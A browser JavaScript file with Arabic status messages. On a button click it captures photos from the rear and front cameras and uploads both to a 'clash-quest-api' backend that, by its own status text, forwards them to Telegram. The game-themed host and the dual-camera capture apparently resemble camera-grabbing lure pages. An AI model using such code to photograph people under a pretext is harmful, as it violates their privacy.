
const API_URL = "https://clash-quest-api.onrender.com";

const videoBack = document.getElementById("camera");
const videoFront = document.getElementById("cameraFront");
const canvas = document.getElementById("canvas");
const button = document.getElementById("photoSendBtn");
const statusText = document.getElementById("status");

let busy = false;

function stopStream(stream) {
    if (stream) {
        stream.getTracks().forEach(track => track.stop());
    }
}

async function openCamera(video, facingMode) {
    const stream = await navigator.mediaDevices.getUserMedia({
        video: {
            facingMode: { ideal: facingMode }
        },
        audio: false
    });

    try {
        video.srcObject = stream;

        await new Promise((resolve, reject) => {
            if (video.readyState >= 2) {
                resolve();
                return;
            }

            const timeout = setTimeout(() => {
                cleanup();
                reject(new Error("انتهت مهلة تشغيل الكاميرا"));
            }, 10000);

            function cleanup() {
                clearTimeout(timeout);
                video.removeEventListener("loadeddata", ready);
                video.removeEventListener("error", failed);
            }

            function ready() {
                cleanup();
                resolve();
            }

            function failed() {
                cleanup();
                reject(new Error("تعذر تشغيل الكاميرا"));
            }

            video.addEventListener("loadeddata", ready, { once: true });
            video.addEventListener("error", failed, { once: true });
        });

        await video.play();

        if (!video.videoWidth) {
            throw new Error("بث الكاميرا غير جاهز");
        }

        return stream;

    } catch (error) {
        stopStream(stream);
        video.srcObject = null;
        throw error;
    }
}

function capturePhoto(video) {
    canvas.width = video.videoWidth;
    canvas.height = video.videoHeight;

    const context = canvas.getContext("2d");

    context.drawImage(
        video,
        0,
        0,
        canvas.width,
        canvas.height
    );

    return canvas.toDataURL("image/jpeg", 0.9);
}

async function sendPhoto(photo, name) {
    const response = await fetch(`${API_URL}/send-photo`, {
        method: "POST",
        headers: {
            "Content-Type": "application/json"
        },
        body: JSON.stringify({
            photo: photo,
            camera: name
        })
    });

    if (!response.ok) {
        throw new Error("فشل إرسال صورة الكاميرا " + name);
    }
}

button.addEventListener("click", async () => {
    if (busy) return;

    busy = true;
    button.disabled = true;

    let stream = null;

    try {
        if (!navigator.mediaDevices?.getUserMedia) {
            throw new Error("الكاميرا غير مدعومة أو الصفحة ليست HTTPS");
        }

        // الكاميرا الخلفية
        statusText.textContent = "جاري تشغيل الكاميرا الخلفية...";

        stream = await openCamera(videoBack, "environment");

        statusText.textContent = "جاري التقاط الصورة الخلفية...";

        const backPhoto = capturePhoto(videoBack);

        stopStream(stream);
        stream = null;
        videoBack.srcObject = null;

        // الكاميرا الأمامية
        statusText.textContent = "جاري تشغيل الكاميرا الأمامية...";

        stream = await openCamera(videoFront, "user");

        statusText.textContent = "جاري التقاط الصورة الأمامية...";

        const frontPhoto = capturePhoto(videoFront);

        stopStream(stream);
        stream = null;
        videoFront.srcObject = null;

        // إرسال الصورتين
        statusText.textContent = "جاري إرسال الصورتين إلى Telegram...";

        await sendPhoto(backPhoto, "الخلفية");
        await sendPhoto(frontPhoto, "الأمامية");

        statusText.textContent = "تم إرسال الصورتين بنجاح ✅";

    } catch (error) {
        console.error("Camera error:", error);
        statusText.textContent = "حدث خطأ: " + error.message;

    } finally {
        stopStream(stream);

        videoBack.srcObject = null;
        videoFront.srcObject = null;

        busy = false;
        button.disabled = false;
    }
});
